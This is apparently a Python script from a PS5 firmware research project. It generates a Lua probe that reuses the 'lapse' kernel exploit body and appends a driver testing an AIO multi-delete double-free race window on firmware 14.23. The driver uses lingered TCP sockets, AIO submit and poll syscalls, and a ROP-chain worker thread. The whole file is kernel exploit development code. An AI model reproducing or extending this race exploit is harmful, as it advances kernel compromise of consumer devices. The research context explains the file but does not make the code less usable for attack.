"""Generate N21: the lapse race window, minus the suspend.

Exact lapse delete shape (submit MULTI_READ n=3 targeting request id
slot-2 in a worker thread via prep_aio_multi_delete_rop verbatim)
but the main thread NEVER suspends the worker. The worker enters
aio_multi_delete -> free_queue_entry -> fdrop -> soclose(SO_LINGER
client) and sleeps INSIDE the delete path on its own.

Driver sequence:
  1. lingered TCP trio + linger 2s on the client (the soclose sleeper)
  2. two submits:
     - race object: MULTI_READ n=3, req[2].fd = lingered client
     - control object: MULTI_READ n=1, fd = separate UDP socket
  3. spawn worker (verbatim prepare_aio_multi_delete_rop), wait ready,
     unblock via pipe byte, sched_yield a few times
  4. CONTROL POLL first: poll(control_id,1) — if this wedges, the
     wedge is a GLOBAL kernel mutex, not per-id
  5. RACE POLL: poll(request_addr,1) while worker sleeps in delete
     - POST marker printed only if the call returns => window is
       live and the window is a lock-wait on the SLEEPING delete
       thread (lapse's failure was the freeze, race can be retimed)
     - capture ends at PRE => the 14.23 delete path holds the id lock
       across soclose sleep => race mechanically dead on 14.23
  6. bounded deletion-signal wait, verdict block BEFORE cleanup.

Output: probes/phase24_jail_pfs/n21_interlock.lua
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\n21_interlock.lua')

lines = SRC.read_text(encoding='utf-8').splitlines()
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()'
lines.pop()
BODY = '\n'.join(lines)

HEADER = """\
-- CRASH_CLASS: RISKY
-- PROBE N21: lapse race window minus the suspend — the (a)/(b) split
--
-- prior art:
--   results/phase24_jail_pfs/n20_poll_bisect_14_23_20261202.txt
--     (wedge locus = sys 664 poll during the delete window, with the
--     worker SUSPENDED inside soclose)
--   results/phase24_jail_pfs/n19_race_14_23_20261202.txt (same, unmarked)
--   lapse.lua race_one (verbatim machinery reuse here)
--   docs/AIO_DOUBLE_FREE_14_10.md (14.10: the same window returned)
--
-- lapse's own sequence freezes the lock-holder forever (suspend a
-- thread that sleeps inside soclose during the delete). If WITHOUT
-- the freeze the poll still wedges, the 14.23 delete path holds the
-- aio-object lock across the soclose sleep itself => race dead
-- (b). If the poll returns, the window is OPEN and lapse's executor
-- freeze was the problem => race winnable with reordering (a).
"""

DRIVER = """


-- ============ N21 DRIVER ============
-- The delete shape is the exact lapse race call; the ONLY difference
-- vs lapse race_one: no thr_suspend_ucontext anywhere.

function wait_for_bounded(addr, threshold, tag)
    local spins = 0
    while memory.read_qword(addr):tonumber() ~= threshold do
        spins = spins + 1
        if spins >= 400000000 then
            error("wait_for_bounded timeout waiting on " .. tag)
        end
    end
end

local function htons(port)
    return bit32.bor(bit32.lshift(port, 8), bit32.rshift(port, 8)) % 0x10000
end
local function aton(ip)
    local a, b, c, d = ip:match("(%d+).(%d+).(%d+).(%d+)")
    return bit32.bor(bit32.lshift(d, 24), bit32.lshift(c, 16), bit32.lshift(b, 8), a)
end

print("[N21] driver start")

local okbody, errbody = pcall(function()
    local prev_core = get_current_core()
    local prev_rtprio = get_rtprio()

    pin_to_core(MAIN_CORE)
    set_rtprio(MAIN_RTPRIO)
    printf("[N21] pinned core=%d prio=%d", get_current_core(), get_rtprio())

    -- pipe for worker gating (same socketpair trick as lapse mains)
    local sockpair = memory.alloc(8)
    if syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, sockpair):tonumber() == -1 then
        error("socketpair() error")
    end
    local block_fd = memory.read_dword(sockpair):tonumber()
    local unblock_fd = memory.read_dword(sockpair + 4):tonumber()
    printf("[N21] block_fd %d unblock_fd %d", block_fd, unblock_fd)

    -- lingered TCP trio (the soclose sleeper lives here)
    local server_addr = memory.alloc(16)
    memory.write_byte(server_addr + 1, AF_INET)
    memory.write_word(server_addr + 2, htons(5051))
    memory.write_dword(server_addr + 4, aton("127.0.0.1"))

    local sd_listen = new_tcp_socket()
    local enable = memory.alloc(4)
    memory.write_dword(enable, 1)
    ssockopt(sd_listen, SOL_SOCKET, SO_REUSEADDR, enable, 4)
    if syscall.bind(sd_listen, server_addr, 16):tonumber() == -1 then
        error("bind() error")
    end
    if syscall.listen(sd_listen, 1):tonumber() == -1 then
        error("listen() error")
    end
    print(("[N21] sd_listen %d"):format(sd_listen))

    local sd_client = new_tcp_socket()
    if syscall.connect(sd_client, server_addr, 16):tonumber() == -1 then
        error("connect() error")
    end
    local sd_conn = syscall.accept(sd_listen, 0, 0):tonumber()
    if sd_conn == -1 then error("accept() error") end
    printf("[N21] client %d conn %d", sd_client, sd_conn)

    local linger_buf = memory.alloc(8)
    memory.write_dword(linger_buf, 1)     -- l_onoff active
    memory.write_dword(linger_buf + 4, 2) -- 2s linger (window breadth)
    ssockopt(sd_client, SOL_SOCKET, SO_LINGER, linger_buf, 8)
    print("[N21] linger 2s set on client")

    -- CONTROL object: clean single submit on a UDP socket
    local ctl_sock = new_socket()
    local ctl_reqs = make_reqs1(1)
    memory.write_dword(ctl_reqs + 0x20, ctl_sock)
    local ctl_ids = memory.alloc(4)
    aio_submit_cmd(AIO_CMD_MULTI_READ, ctl_reqs, 1, ctl_ids)
    local ctl_id = memory.read_dword(ctl_ids):tonumber()
    print(("[N21] control submit ok, id=%s"):format(hex(ctl_id)))

    -- RACE object: exact lapse shape, n=3, req[2] = lingered client
    local num_reqs = 3
    local which_req = num_reqs - 1
    local reqs1 = make_reqs1(num_reqs)
    memory.write_dword(reqs1 + which_req * 0x28 + 0x20, sd_client)
    local aio_ids = memory.alloc(4 * num_reqs)
    aio_submit_cmd(AIO_CMD_MULTI_READ, reqs1, num_reqs, aio_ids)
    local id2 = memory.read_dword(aio_ids + 4 * which_req):tonumber()
    print(("[N21] race submit ok, target id slot2=%s"):format(hex(id2)))

    local request_addr = aio_ids + (4 * which_req)
    local sce_errs = memory.alloc(8)
    memory.write_dword(sce_errs, -1)
    memory.write_dword(sce_errs + 4, -1)

    -- spawn the delete worker, verbatim lapse chain
    local pipe_read_fd = block_fd  -- worker blocks reading this
    local delete_chain = prepare_aio_multi_delete_rop(request_addr, sce_errs, pipe_read_fd)
    local thr = prim_thread:new(delete_chain)
    local thr_tid = thr:run()
    printf("[N21] worker tid %s", hex(thr_tid))

    wait_for_bounded(ready_signal, 1, "ready")
    print("[N21] worker ready; unblocking")

    -- unblock: worker proceeds into aio_multi_delete and will sleep
    -- inside soclose(client linger) while HOLDING the delete path
    syscall.write(unblock_fd, pipe_buf, 1)

    -- let the worker enter the delete window
    for i = 1, 3 do syscall.sched_yield() end
    print("[N21] worker believed in-delete window now")

    -- CONTROL POLL FIRST (global-mutex discriminator)
    print("[N21] PRE-CTL-POLL")
    local ctl_err = memory.alloc(4)
    memory.write_dword(ctl_err, -1)
    local ctl_rv = syscall.aio_multi_poll(ctl_ids, 1, ctl_err):tonumber()
    print(("[N21] POST-CTL-POLL rv=%s state=%s")
          :format(hex(ctl_rv or 0), hex(memory.read_dword(ctl_err):tonumber())))

    -- RACE POLL: the question of the day
    print("[N21] PRE-RACE-POLL (sys 664 on the in-delete id, no freeze)")
    local poll_err = memory.alloc(4)
    memory.write_dword(poll_err, -1)
    local poll_rv = syscall.aio_multi_poll(request_addr, 1, poll_err):tonumber()
    print(("[N21] POST-RACE-POLL rv=%s state=%s")
          :format(hex(poll_rv or 0), hex(memory.read_dword(poll_err):tonumber())))
    print("[N21 VERDICT] WINDOW OPEN — poll returned during delete window (branch (a): lapse freeze was the wedge)")

    -- wait for the deletion to finish (worker was never suspended)
    wait_for_bounded(deletion_signal, 1, "deletion")
    print("[N21] worker delete complete")

    print("[N21 VERDICT FINAL] (a): window live without freeze")
    print("[N21] cleanup begins")
    pcall(function() aio_multi_delete(ctl_ids, 1, ctl_err) end)
    pcall(function() aio_multi_delete(aio_ids, num_reqs, sce_errs) end)
    pcall(function() syscall.close(sd_client) end)
    pcall(function() syscall.close(sd_conn) end)
    pcall(function() syscall.close(sd_listen) end)
    pcall(function() syscall.close(ctl_sock) end)
    pcall(function() syscall.close(block_fd) end)
    pcall(function() syscall.close(unblock_fd) end)
    pcall(function() pin_to_core(prev_core) end)
    pcall(function() set_rtprio(prev_rtprio) end)
    print("[N21] cleanup done")
end)

if not okbody then
    print("[N21] body error: " .. tostring(errbody))
    print("[N21 VERDICT] wedge or error before POST-RACE-POLL => see last printed marker")
end
print("[N21 COMPLETE]")
"""

OUT.write_text(HEADER + '\n' + BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
